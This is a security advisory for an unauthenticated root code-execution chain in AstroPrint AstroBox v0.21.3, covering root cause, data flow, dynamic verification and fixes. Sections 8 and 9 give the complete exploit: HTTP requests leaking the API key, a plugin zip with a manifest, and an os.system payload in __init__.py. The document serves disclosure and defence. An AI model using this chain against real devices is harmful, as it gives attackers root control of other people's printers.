# AstroPrint AstroBox v0.21.3 - Unauthenticated Plugin Install Remote Code Execution

## 1. Overview

### The finding

AstroPrint's AstroBox is a wireless control box for 3D printers, distributed as an OctoPrint fork for
Raspberry Pi hardware. The analyzed image is AstroBox v0.21.3: Raspbian Buster 10 on ARM armhf, Python
2.7.16, Flask 0.12.2 with werkzeug 0.9.6, and an haproxy front end on port 80 with TLS disabled
(`ssl:false`) that forwards cleartext HTTP to the Flask application on 127.0.0.1:5000. The application
process runs as root.

The finding is an unauthenticated plugin-installation chain. The index page at `GET /` is served without
an authentication decorator and embeds the instance UI_API_KEY in the rendered HTML, so any client that
can reach the HTTP port can read the key. That key is accepted by `@restricted_access` as a direct-access
credential, including for the settings API that manages plugins. The upload endpoint
`POST /api/settings/software/plugins` accepts a zip archive and validates the file name extension and the
`plugin.yaml` manifest, but not the Python code inside. The install endpoint
`POST /api/settings/software/plugins/install` extracts the archive under the user plugins directory and
calls `importlib.import_module()` on the plugin module. Python executes the module-level body of the
attacker's `__init__.py` during that import, so the attacker's code runs inside the application process
as root. The install call then returns HTTP 500 "Unable to Install" because the plugin defines no
`__plugin_instance__`, but the import has already happened. This advisory classifies the weakness as
CWE-434, unrestricted upload of a file with a dangerous type.

### Product, platform and source recovery

The research record describes the device as an AstroPrint OctoPrint fork running on a Raspberry Pi:
Raspbian Buster 10, ARM armhf, Python 2.7.16, Flask 0.12.2 and werkzeug 0.9.6, with haproxy listening on
port 80 in cleartext (`ssl:false`) and proxying to the Flask application on 127.0.0.1:5000. The
application process is recorded as running as root. The shipped Python code was recovered from `.pyo`
files in Python 2.7 bytecode form with uncompyle6 3.9.3, which restored 237 files to `/tmp/astrorev/`.
The relevant modules are `astroprint/api/settings.py`, `astroprint/plugin/__init__.py`,
`octoprint/server/util.py` and `octoprint/server/__init__.py`.

### Verification boundary at the top

One boundary belongs before any reading of the result. The dynamic evidence in the record was not
collected from a physical AstroBox or Raspberry Pi. The product image was run under `qemu-arm-static` in
a chroot of the device root filesystem on a cloud-hosted server, the Flask application was bound to
127.0.0.1:5000, and the exploit sent its requests to that address. The deployment state was
`server.firstRun: false` with `api.enabled: true`, described in the record as a simulation of a real
device that has completed setup. The app command recorded in the run is
`/usr/local/bin/qemu-arm-static /usr/bin/python2 -OO /AstroBox/run --host 127.0.0.1 --port 5000` with
`USER=root`. The record documents three independent executions that each produced a marker containing
`uid=0(root) gid=0(root) groups=0(root)`; the recorded run's marker file was owned by `root:root`. A
control without the API key returned HTTP 401 and produced no marker. The recorded exploit output labels
the target as `http://127.0.0.1:5000`; no request through the haproxy port 80 listener is recorded. That
is the verification boundary, and everything below stays inside it.

## 2. Vulnerability Summary

### Summary table

| Item | Value established by the research record |
|---|---|
| Vendor | AstroPrint |
| Product | AstroBox v0.21.3, OctoPrint fork, 3D-printer wireless control box |
| Version analyzed | v0.21.3 |
| Platform | Raspberry Pi, Raspbian Buster 10, ARM armhf, Python 2.7.16 |
| Web stack | haproxy :80 (HTTP cleartext, `ssl:false`) to Flask 0.12.2 / werkzeug 0.9.6 on 127.0.0.1:5000 |
| Application identity | root |
| Authentication class | Unauthenticated - the plugin-install endpoint accepts requests without a session |
| Key disclosure | `GET /` has no authentication decorator and embeds `var UI_API_KEY = "<hex>";` |
| Additional unauthenticated endpoint | `GET /astrobox/identify` returns firstRun, version and boxId |
| Upload endpoint | `POST /api/settings/software/plugins` |
| Install endpoint | `POST /api/settings/software/plugins/install` |
| Archive validation | `.zip` file name, `plugin.yaml` keys, `min_api_version <= PLUGIN_API_VERSION` (1), not already installed, no code review |
| Sink | `importlib.import_module()` in `_loadPlugin` |
| Observed marker | `uid=0(root) gid=0(root) groups=0(root)` |
| Preconditions | `server.firstRun: false`, `api.enabled: true`, network reach to the HTTP service |
| CWE | CWE-434 |
| Published score | 9.8 Critical - `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Verification method | `qemu-arm-static` chroot, application on 127.0.0.1:5000, not physical hardware |

### Mechanics

The chain has four requests in three stages, and every stage is present in the research record:

1. `GET /` reaches the OctoPrint-derived index page without any authentication decorator. The page is
   rendered from `app.jinja2` with the instance UI_API_KEY passed to the template, and the response
   contains a JavaScript assignment of the form `var UI_API_KEY = "<32 hex>";`. The recorded run
   observed the key in that position.
2. `POST /api/settings/software/plugins` is protected by `@restricted_access`, but the request presents
   the leaked value in `X-Api-Key`. When the presented key equals the instance UI key, the decorator
   returns the view directly; the settings side of the check is not reached.
3. `checkFile` accepts the uploaded archive based on its `.zip` name, its `plugin.yaml` manifest keys
   and the `min_api_version` bound. The record states explicitly that it performs no code content
   review.
4. `POST /api/settings/software/plugins/install` supplies the server-side archive path returned by the
   upload. `installFile` extracts the archive to `userPluginsDir/<id>` and calls `_loadPlugin`. The
   plugin directory is already on `sys.path` because `loadPlugins` inserts `userPluginsDir` into `sys.path` at startup
   at index 10 (the recorded `insert(10, userPluginsDir)` call). `importlib.import_module()` then executes the
   attacker-supplied `__init__.py` module body. The request returns HTTP 500 because the plugin lacks
   `__plugin_instance__`, after the module-level code has run.

The recorded run used the plugin id `com.evil.rce.283dec62`, whose module directory is
`com_evil_rce_283dec62` after the record's `replace('.', '_')` transformation. The upload response
returned a `tmp_file` of `/tmp/evil.zip`, and the install request carried that path.

### Preconditions

1. The device has completed setup: the recorded deployment state sets `server.firstRun` to false and
   `api.enabled` to true. The record models an initialized device and does not state that this state is
   the factory default.
2. The attacker can reach the HTTP service. The research run used loopback; the product description in
   the record shows haproxy on port 80 fronting the application on 127.0.0.1:5000.
3. No operator credential, session, user interaction or man-in-the-middle position is required. The
   only request secret is the UI key that the unauthenticated index page discloses.

## 3. Authentication Boundary

### The authentication model

The record describes AstroBox API authentication as API-key based rather than login-session based.
`@restricted_access` in `octoprint/server/util.py` accepts three key classes:

- the instance UI key, `UI_API_KEY`, described in the record as a per-start random value derived from
  `uuid.uuid4().bytes` in hex at `octoprint/server/__init__.py:297`, with a preference for
  `settings['api']['key']`;
- the settings API key, `settings['api']['key']`;
- a user API key reached through `findUser`.

The recorded decorator behaviour is:

```python
def restricted_access(func, apiEnabled=True):
    @wraps(func)
    def decorated_view(*args, **kwargs):
        if settings().getBoolean(['server', 'firstRun']) and (userManager is None or not userManager.hasBeenCustomized()):
            return make_response("AstroBox isn't setup yet", 403)
        else:
            apikey = getApiKey(request)
            if settings().get(['api', 'enabled']) and apiEnabled and apikey is not None:
                if apikey != octoprint.server.UI_API_KEY:
                    ...   # settings API key or user API key
                else:
                    return func(*args, **kwargs)   # UI_API_KEY: direct access, no permission check
            return make_response('Invalid Api Key or API Disabled', 401)
```

Two conditions gate this path. If `server.firstRun` is true and no user manager exists or no user has
been customized, the decorator returns HTTP 403 with `AstroBox isn't setup yet` before examining the key.
Otherwise the API must be enabled, `apiEnabled` must be true, and a key must be present. The recorded
deployment state has `firstRun: false` and `api.enabled: true`, so the gate is open. A key equal to the
UI key takes the direct branch. A key that is not equal to the UI key goes to the settings-key or
user-key path. A missing or unmatched key produces HTTP 401.

### The key disclosure

The index route in `octoprint/server/__init__.py` has no authentication decorator. The record states that
it renders `app.jinja2` and passes the UI_API_KEY to the template as `uiApiKey`, producing HTML that
contains the value. The recorded run's page showed:

```javascript
var UI_API_KEY = "9AAE59E69BA142CE89A2F8B94B5916AB";
```

The disclosure does not require a session, a password, a prior key or user interaction. A separate
unauthenticated endpoint, `GET /astrobox/identify`, returns `firstRun`, `version` and `boxId`, which lets
a client learn the setup state and version of the target before attempting the plugin path. Neither
request is part of a login flow.

### Dynamic authentication checks

The record's dynamic checks separate the boundary from the key:

- `GET /api/settings/camera` with no key returned HTTP 401.
- The same request with a wrong key returned HTTP 401.
- The same request with the UI key returned HTTP 200.
- A control upload and install sent without `X-Api-Key` returned HTTP 401 and created no marker.

The first three results establish that the settings API is key-gated and that the leaked key satisfies
the gate. The control establishes that the exploit's marker is attributable to requests that present the
key, not to the upload or install endpoints accepting anonymous requests outright. The control is
recorded as HTTP 401; the reduced decorator excerpt above shows a different body string on its 401
fallback. The status result is the load-bearing observation in both places, so this advisory uses the
status.

The authentication class for the finding is therefore unauthenticated in the sense stated at the top:
the plugin-install endpoint accepts requests without a session. It is not a session-forgery finding, and
it does not bypass a gate by technical parsing. It consumes a key that the same unauthenticated service
publishes to any client that asks. That is why the CVSS privilege requirement is None rather than Low:
obtaining the key does not require the attacker to hold any account, role or prior credential, and the
record's own unauthenticated `GET /` is the step that supplies it.

### What this boundary does and does not do

- It does not forge, steal or replay a login session. The record describes no session on this path.
- It does not use default credentials. The only request value is an instance key disclosed by the
  unauthenticated index page.
- It does not need a man-in-the-middle position. Cleartext HTTP is part of the deployment, but the key
  is read from the server's own unauthenticated response.
- It does not defeat CSRF or user-role checks; none is recorded on these API endpoints.
- It does rely on the recorded deployment state: `server.firstRun: false` and `api.enabled: true`. The
  record models this state and does not claim it is the factory default.

## 4. Attack Surface

### Network surface and deployment

The product description in the record places haproxy on port 80 with HTTP cleartext (`ssl:false`) in
front of the Flask application on 127.0.0.1:5000. The app process runs as root. The research environment
runs the same application under `qemu-arm-static` in a chroot of the device root filesystem on a
cloud-hosted server, with the app listening on 127.0.0.1:5000. The recorded exploit targets that loopback
address. Whether the port 80 front end is exposed beyond a local network is a deployment property the
record does not measure.

### Candidate entry points in the record

- `GET /` - unauthenticated index page that discloses the UI_API_KEY and the UI shell.
- `GET /astrobox/identify` - unauthenticated version/setup-state/boxId endpoint.
- Settings API under `/api/settings/...` - protected by `@restricted_access`; the record's camera
  endpoint is the authentication probe, and the plugin endpoints are the operational surface.
- `POST /api/settings/software/plugins` and `POST /api/settings/software/plugins/install` - the
  upload-and-install pair that carries attacker content into the plugin manager.

The plugin pair is the only surface used in the recorded chain. The attack surface that matters is not a
command parser in the HTTP handler: it is the file handling and module loading performed by
`checkFile`, `installFile` and `_loadPlugin` after a legitimate-looking API request.

### Recorded exclusions

The research record also tested and ruled out other command-injection surfaces. Reproducing them here
keeps the scope of the finding narrow and shows which paths were not used:

| Surface | Reason recorded for exclusion |
|---|---|
| Camera MJPEG streamer, `sarge` | The recorded `sarge` `Command.__init__` parses with `shell_shlex` only when `args` is a string; a list is passed to `Popen(list)` and has no metacharacter injection. The recorded `mjpeg.py` `startStreamer` uses the list form. |
| `checkOnline` ping | The address is hardcoded (8.8.8.8 and similar), not user-controlled. |
| `findProcess` / `isProcessRunning` | Dead code with no callers. |
| `GCodeAnalyzer` | `self.filename` is neutralized by `secure_filename`. |
| External-drive mount | The partition and directory values come from udev kernel detection, not HTTP input. |

These exclusions do not reduce the impact of the plugin chain; they mark the boundaries of what the
record established. The plugin path is sufficient on its own: an unauthenticated key disclosure
followed by an upload whose contents are executed at import.

## 5. Sink Identification

### The install endpoint

The install route is the trigger. Its reduced form is:

```python
@api.route('/settings/software/plugins/install', methods=['POST'])
@restricted_access
def installSoftwarePlugin():
    data = request.json
    file = data.get('file', None)
    if file:
        pm = pluginManager()
        if pm.installFile(file):
            return jsonify()
        return make_response('Unable to Install', 500)
```

The request body is JSON with a `file` value. The handler passes that value to the plugin manager's
`installFile`. The upload endpoint has already produced the value in its `tmp_file` response field; the
recorded run used `/tmp/evil.zip`.

### Extraction

`installFile` is where the archive becomes code on disk:

```python
def installFile(self, filename):
    if os.path.isfile(filename):
        userPluginsDir = settings().getBaseFolder('userPlugins')
        zip_ref = zipfile.ZipFile(filename, 'r')
        pluginInfo = zip_ref.open('plugin.yaml', 'r')
        definition = yaml.safe_load(pluginInfo)
        pluginId = definition.get('id')
        if pluginId:
            pluginDir = os.path.join(userPluginsDir, pluginId.replace('.', '_'))
            zip_ref.extractall(pluginDir)
            zip_ref.close()
            return self._loadPlugin(pluginId.replace('.', '_')) is not None
```

The archive's `plugin.yaml` determines `pluginId`. The record's recorded plugin id
`com.evil.rce.283dec62` becomes directory and module name `com_evil_rce_283dec62`. `extractall`
writes the archive contents under the user plugins directory. The next call, `_loadPlugin`, is the
point at which the code is executed.

### The import

The reduced `_loadPlugin` excerpt in the record is:

```python
def _loadPlugin(self, pluginDir, modulePrefix=''):
    try:
        plugin = importlib.import_module(modulePrefix + pluginDir)
        instance = plugin.__plugin_instance__
        ...
    except ImportError:
        ...
```

`importlib.import_module()` executes the module body. For an attacker-supplied `__init__.py`, the
module-level statements are the payload. The record states that `os.system(...)` in that body runs
before `plugin.__plugin_instance__` is accessed, and that the missing instance attribute results in the
HTTP 500 `Unable to Install`. The recorded application log line names the failure:

```
PluginManager - ERROR - Failed to initialize com_evil_rce ... AttributeError: 'module' object has no attribute '__plugin_instance__'
```

The error path and the code-execution path share the same import: the module has already executed by
the time the attribute lookup fails. The record's `_loadPlugin` excerpt shows an `except ImportError`
clause while its narrative describes the missing instance attribute being caught and the install
returning 500. That difference does not change the recorded observation - the marker exists, the
response is 500, and the log shows the post-import attribute error - but it is recorded here rather than
resolved by inference.

### Module resolution and execution identity

At startup, `loadPlugins` inserts the user plugins directory into `sys.path` at index
10 (the recorded `insert(10, userPluginsDir)` call). That is why `importlib.import_module('com_evil_rce_283dec62')`
can resolve the extracted directory. The import is not sandboxed by the record: the application process
runs as root, and the marker created by the recorded payload contains `uid=0(root) gid=0(root) groups=0(root)`.
The recorded marker file's owner is `root:root`. The sink is therefore Python module import inside a
root application process, not a shell conversion of request text. The plugin code may itself invoke a
shell, and the recorded payload uses `os.system`, but the product's defect is that it imports the
attacker's module.

## 6. Source Identification

### The upload endpoint

The untrusted source is the uploaded archive. The upload route's reduced form is:

```python
@api.route('/settings/software/plugins', methods=['POST'])
@restricted_access
def uploadSoftwarePlugin():
    file = request.files['file']
    pm = pluginManager()
    r = pm.checkFile(file)
    if 'error' in r:
        return make_response(r['error'], 500)
    return jsonify(r)
```

The record describes `checkFile` as performing these steps:

1. The file name must contain the `.zip` extension.
2. The upload is saved to `gettempdir()/secure_filename(filename)`.
3. The zip is opened, `plugin.yaml` is read, and the manifest is parsed with `yaml.safe_load`.
4. The required manifest keys `id`, `name`, `version`, `min_api_version` and `providers` are validated,
   the `min_api_version` must be less than or equal to `PLUGIN_API_VERSION` (1), and the plugin must not
   already be installed.
5. No code content review is performed. The function returns `{"tmp_file": <path>, "definition": <yaml>}`.

The returned JSON is what links the two requests. The upload response in the recorded run showed the
`tmp_file` value `/tmp/evil.zip` and a `definition` object containing the plugin's metadata. The install
request's `file` field then carries that server-side path. An attacker who controls the uploaded zip
controls the `plugin.yaml` values that become the directory and module name, and controls the
`__init__.py` that is executed at import.

### What the manifest validation does not constrain

The recorded manifest fields are metadata plus the import version bound. The required key list is
`id`, `name`, `version`, `min_api_version` and `providers`. The validator checks that the keys exist and
that `min_api_version` is no greater than 1. It does not validate a signature, a hash, a publisher, a
whitelist of plugin ids or the contents of any Python file. The record states this absence directly. The
recorded run's archive was 416 bytes and passed with HTTP 200. The source is therefore not just a
mis-typed file: it is a complete Python module accepted as a plugin.

### Data that becomes control data

The attacker-controlled data has two destinations:

- The plugin id in `plugin.yaml` becomes `pluginId.replace('.', '_')`, which is both the extraction
  directory name under `userPluginsDir` and the module argument to
  `importlib.import_module`.
- The archive's `__init__.py` becomes the module body executed at import.

The upload's `tmp_file` path also travels from the server's response back into the install JSON. The
record's chain uses only the returned path; the analysis does not claim an arbitrary-path install beyond
the recorded behavior.

## 7. Data Flow

### End-to-end path

```
[attacker]                                      [AstroBox v0.21.3]
    | GET /  (no authentication)                     |
    |------------------------------------------------>| index page renders app.jinja2
    |<------------------------------------------------| var UI_API_KEY = "<32 hex>";
    |                                                 |
    | POST /api/settings/software/plugins             |
    | X-Api-Key: <leaked UI_API_KEY>                  |
    | multipart file=evil.zip                         |
    |------------------------------------------------>| checkFile: .zip name +
    |                                                 |   plugin.yaml keys + min_api_version
    |<------------------------------------------------| HTTP 200, {"tmp_file": "/tmp/evil.zip", ...}
    |                                                 |
    | POST /api/settings/software/plugins/install     |
    | X-Api-Key: <leaked UI_API_KEY>                  |
    | {"file": "/tmp/evil.zip"}                       |
    |------------------------------------------------>| installFile: extractall(userPluginsDir/<id>)
    |                                                 | _loadPlugin: importlib.import_module(<id>)
    |                                                 | __init__.py module body -> os.system(...)
    |<------------------------------------------------| HTTP 500 "Unable to Install"
    |                                                 | (root marker already created)
```

### Properties of the flow

- Three HTTP requests are recorded: one GET to leak the key, one multipart POST to upload, and one JSON
  POST to install. The key is reused on the two protected requests.
- The attacker does not need to control the server's shell command parser. The product's own plugin
  loader performs the import that executes the attacker module.
- The upload response is a JSON document containing the path that the install request needs. The
  recorded run shows the path `/tmp/evil.zip`.
- The import and the error share one call. The recorded install response is HTTP 500, while the marker
  and the application log show that the module body executed. A failed HTTP status is therefore a
  misleading success signal for the attacker.
- The HTTP leg is cleartext on the deployment's haproxy listener (`ssl:false`), but the chain does not
  require interception: the key is disclosed by the unauthenticated index response itself.
- The recorded key value in the analysis is the value captured in that run; the record describes the UI
  key as a per-start random value, and the unauthenticated page discloses the current value.

## 8. Exploit Construction

### The delivered PoC

The PoC shipped with this advisory is `exploit/astroprint_astrobox_plugin_install_poc.py`, adapted from
the recorded exploit. It is a standard-library Python client with `--target` and `--port` options, a
default target of 192.0.2.10 (the documentation address used in this package) and a default port of
5000. It takes an optional `--marker` path, defaulting to `/tmp/astro_rce_marker`, and restricts the
injected action to an identity write into that marker file. It does not accept an arbitrary command,
does not brute-force credentials and does not perform destructive actions. The recorded exploit took a
command argument; the delivered PoC deliberately narrows that surface to the marker operation required
for verification.

### Request shapes

The key is read from the index response:

```http
GET / HTTP/1.1
Host: 192.0.2.10:5000

HTTP/1.1 200 OK
...
var UI_API_KEY = "<32 hex>";
```

The upload is a multipart POST carrying the archive and the leaked key in `X-Api-Key`:

```http
POST /api/settings/software/plugins HTTP/1.1
Host: 192.0.2.10:5000
X-Api-Key: <leaked UI_API_KEY>
Content-Type: multipart/form-data; boundary=----astroboxexploit<random>

<multipart file field named file, filename evil.zip, content-type application/zip>
```

The install request carries the returned server-side path as JSON:

```http
POST /api/settings/software/plugins/install HTTP/1.1
Host: 192.0.2.10:5000
X-Api-Key: <leaked UI_API_KEY>
Content-Type: application/json

{"file": "/tmp/evil.zip"}
```

### The archive

The archive is built at run time with a fresh plugin id of the form `com.evil.rce.<8 hex>`, matching the
recorded run's `com.evil.rce.283dec62` shape. Its manifest carries the required fields. A reconstructed
archive is:

```yaml
id: com.evil.rce.283dec62
name: AstroBox RCE Test
version: 1.0
min_api_version: 1
author: test
description: test
providers:
  - foo
```

The module body uses the recorded `os.system` pattern. The delivered PoC was built to write only an
identity marker:

```python
import os
try:
    os.system('id > /tmp/astro_rce_marker 2>&1')
except Exception:
    pass
```

The recorded dynamic run used a marker named `/tmp/astro_rce_marker_fresh`; the recorded exploit script's
default marker was `/tmp/astro_rce_marker`. Both name the same kind of identity capture. The plugin id
used in the recorded run was `com.evil.rce.283dec62`, and the upload response returned
`tmp_file: "/tmp/evil.zip"`.

### What the PoC intentionally avoids

- It does not guess, brute-force or harvest credentials. The UI key comes from the unauthenticated
  index page and no user account is involved.
- It does not attempt a destructive command. The only default action is an `id` redirection into the
  chosen marker path.
- It does not attempt persistence, reverse shells, lateral movement or file modification beyond the
  marker; the plugin archive itself is an unavoidable part of the recorded chain and is written to the
  server's upload temporary path and user plugins directory by the product.
- It reports raw HTTP status and response content for the recorded steps instead of interpreting
  device-side state. Verification of the marker requires access to the target filesystem, as in the
  recorded run.

## 9. Dynamic Verification

### Recorded environment

| Element | Value |
|---|---|
| Verification host | cloud-hosted server, product root filesystem in `/mnt/astro` |
| Execution mode | `qemu-arm-static` chroot; application bound to 127.0.0.1:5000 |
| Target | AstroBox v0.21.3 |
| Deployment state | `config.yaml` `server.firstRun: false`, `api.enabled: true` |
| Application launcher | `/usr/local/bin/qemu-arm-static /usr/bin/python2 -OO /AstroBox/run --host 127.0.0.1 --port 5000` |
| Process identity | `USER=root` |
| Recorded exploit | standard-library Python 2 script, English stdout, `LC_ALL=C` |
| Observation | marker file content and owner on the target filesystem |

### Recorded result

The recorded exploit output, with the per-run plugin id and key as captured, shows the four steps:

```
=== AstroBox Unauth RCE ===
[*] Target: http://127.0.0.1:5000
[*] Step 1: GET / to leak UI_API_KEY (no authentication)...
[+] UI_API_KEY leaked: 9AAE59E69BA142CE89A2F8B94B5916AB
[*] Step 2: building malicious plugin zip (id=com.evil.rce.283dec62)...
[+] plugin zip built: 416 bytes
[*] Step 3: POST /api/settings/software/plugins (upload zip)...
[*] upload response: HTTP 200
[+] plugin saved server-side at: /tmp/evil.zip
[*] Step 4: POST /api/settings/software/plugins/install (trigger importlib RCE)...
[*] install response: HTTP 500
[*] install body: Unable to Install
[+] importlib.import_module executed plugin __init__.py -> RCE triggered
```

The marker content read back from the target was:

```
uid=0(root) gid=0(root) groups=0(root)
```

The recorded marker file owner was `root:root`. The application log records the post-import state:

```
PluginManager - ERROR - Failed to initialize com_evil_rce ... AttributeError: 'module' object has no attribute '__plugin_instance__'
```

The HTTP responses and the marker together describe the chain: upload returned 200, install returned
500, the log shows the plugin import reached the missing instance attribute, and the marker proves the
payload executed as root. The upload was validated by `checkFile`; the install request was accepted by
`@restricted_access`; the `__init__.py` was imported by the application.

### Control and re-execution

The record's control omitted `X-Api-Key` from the upload and install requests. Both returned HTTP 401
and no marker was created. That negative is what ties the marker to the key-gated chain rather than to
the upload or install endpoints accepting anonymous requests unconditionally.

The record also states that three independent executions produced root markers. The main recorded run
produced the marker above; the additional executions are described as independent with their own marker
contents containing `uid=0(root) gid=0(root) groups=0(root)`. That is the basis for the identity claim
here.

### Verification boundary and negatives

- The dynamic run used `qemu-arm-static` in a chroot of the device root filesystem; no physical AstroBox
  or Raspberry Pi is recorded as having been driven.
- The recorded requests went to the Flask application at 127.0.0.1:5000. No request through the haproxy
  port 80 listener is recorded.
- The deployment state was deliberately set to `firstRun: false` and `api.enabled: true`; the record
  does not establish factory-default state from this run.
- No man-in-the-middle, no password and no operator account were used. The requests carried the leaked
  UI key.
- Versions other than v0.21.3 were not analyzed, and other AstroPrint products were not tested.
- Persistence after removal, behavior on a physical device, and any path beyond the recorded plugin
  chain were not tested and are not claimed.

## 10. Reachability and Security Impact

### Reachability

The chain is reachable by any client that can send HTTP requests to the service. The recorded run used
loopback 127.0.0.1:5000, and the product description in the record places haproxy on port 80 in front of
the same application. The record does not measure whether that port is reachable from a wide-area
network or from an untrusted local segment; it establishes the HTTP path and the unauthenticated key
disclosure. The exposure boundary is the reach of the HTTP service, because the attacker obtains the key
from the service itself with an unauthenticated GET. The record's own conclusion describes the run as
cleartext HTTP, with no credentials and no man-in-the-middle.

The requirement for a `firstRun: false` and `api.enabled: true` deployment narrows the affected set to
devices that have completed setup and enabled the API. That is the deployment state the record models,
and it is the state an ordinary initialized device is being modeled as. The record does not say this
state is factory-default; the claim here follows the record.

### Impact

Code execution as the application process was recorded with root credentials: the marker contains
`uid=0(root) gid=0(root) groups=0(root)` and the file is owned by `root:root`. On a 3D-printer control
box this is the authority of the device's control service, not a sandboxed per-plugin identity. The
record does not enumerate a narrower confinement. Root code execution gives an attacker the device's
file system, configuration, running services and availability. The record documents the root marker and
the application's plugin import; it does not test persistence, physical consequences or lateral movement,
and this advisory does not claim them.

The unauthenticated key disclosure also removes the usual prerequisite of a device login. The attacker
does not need to know a password, does not need a user session and does not need to intercept traffic.
The index response supplies the key, and the plugin endpoints accept it. That combination is what makes
the finding higher impact than a post-authentication plugin-install flaw: the attacker converts a
publicly served page into a root-level code path without a credential.

The chain's HTTP result is not a reliable failure signal. The recorded install returned HTTP 500
`Unable to Install` after the import had executed, so an operator monitoring only HTTP status would see
a failed install while the payload had already run. The recorded application log does show the plugin
initialization error, which is a detection opportunity but not a prevention.

## 11. Fix Recommendations

1. Stop disclosing the UI_API_KEY to unauthenticated clients. The index route in the recorded source has
   no authentication decorator and embeds the key in HTML. Either require authentication before rendering
   the UI key or remove the key from the page. If a UI-level credential remains, limit it to read-only
   operations and do not let it authorize plugin installation or other high-risk writes. The record's own
   first fix is along these lines.
2. Do not treat the UI_API_KEY as sufficient for plugin installation. The install path should require a
   separate administrator credential or an authorization check that the general UI key cannot satisfy.
   The record's second fix calls for an independent administrator credential for plugin installation.
3. Authenticate plugin packages. Add signature verification and reject unsigned plugin archives. The
   recorded `checkFile` validates only the archive name and manifest fields and explicitly does no code
   review; a signature or equivalent integrity gate is the control that the manifest check is not.
4. Enable TLS by default. The recorded deployment uses haproxy on port 80 with `ssl:false`, so the leaked
   key, the plugin archive and the install request travel in cleartext. The record's fourth fix is to
   enable HTTPS by default.
5. Reduce the application's privilege. The recorded application process runs as root. A dedicated
   low-privilege identity for the web application would not fix the unauthenticated upload or the import
   behavior, but it would cap the consequence of this and other defects. This is a defense-in-depth
   recommendation beyond the record's four listed fixes.
6. Restrict network exposure until a fix is available. Keep the HTTP service off untrusted networks and
   limit which hosts can reach it. The chain needs nothing beyond reachability of that service and the
   unauthenticated index response.
7. Monitor plugin activity and treat unexpected uploads or installs as compromise indicators. Because
   the install response can be HTTP 500 after the import, alerting should include the plugin manager's
   log messages and the appearance of new files under the user plugins directory, not only successful
   HTTP responses.
8. Add regression tests for the boundary: an unauthenticated `GET /` must not yield a usable key, and a
   UI-level key must not authorize `POST /api/settings/software/plugins` or its install endpoint. The
   recorded control (no key returns 401 and no marker) is a starting negative, but the fix needs a
   positive test that the leaked-key path itself is closed.

## 12. CWE

The advisory classifies this finding as CWE-434, Unrestricted Upload of File with Dangerous Type. The
mapping rests on the recorded mechanics rather than on the payload's final tool: the product accepts an
uploaded archive at `POST /api/settings/software/plugins`, extracts it into the user plugins directory,
and imports its `__init__.py` through `importlib.import_module()` from
`POST /api/settings/software/plugins/install`. The uploaded file's type is not a passive document: it is
a Python module whose module-level statements execute when the plugin manager imports it. The only
content checks recorded are the `.zip` file name, the `plugin.yaml` manifest keys, the
`min_api_version` bound and a not-already-installed check; the record states that there is no code
content review. An unrestricted upload of code that the product then executes is the definition of this
class.

The authorization defect is part of the same weakness's reachability rather than a separate
classification: `@restricted_access` would normally be the gate in front of the upload and install
endpoints, but the gate accepts the UI_API_KEY, and the UI_API_KEY is disclosed by the unauthenticated
index page. The record's dynamic control (no key, HTTP 401, no marker) and its successful run (leaked
key, upload 200, install 500, root marker) show the difference between the two states. In the successful
state, the product has performed both halves of CWE-434: it accepted a file of a type it executes and
then executed it.

The recorded payload uses `os.system('id > ... 2>&1')` inside the plugin module, and the resulting
marker is the proof of execution. That command is the test payload's chosen effect, not a separate
command-injection surface in the HTTP handler; the HTTP handler's defect is the file upload and module
import. The marker's root identity follows from the recorded application process's identity and is
reported with the verification boundary in sections 1 and 9. Identifier: no identifier assigned.

---
Written by the 0day Rubbish Research Team.
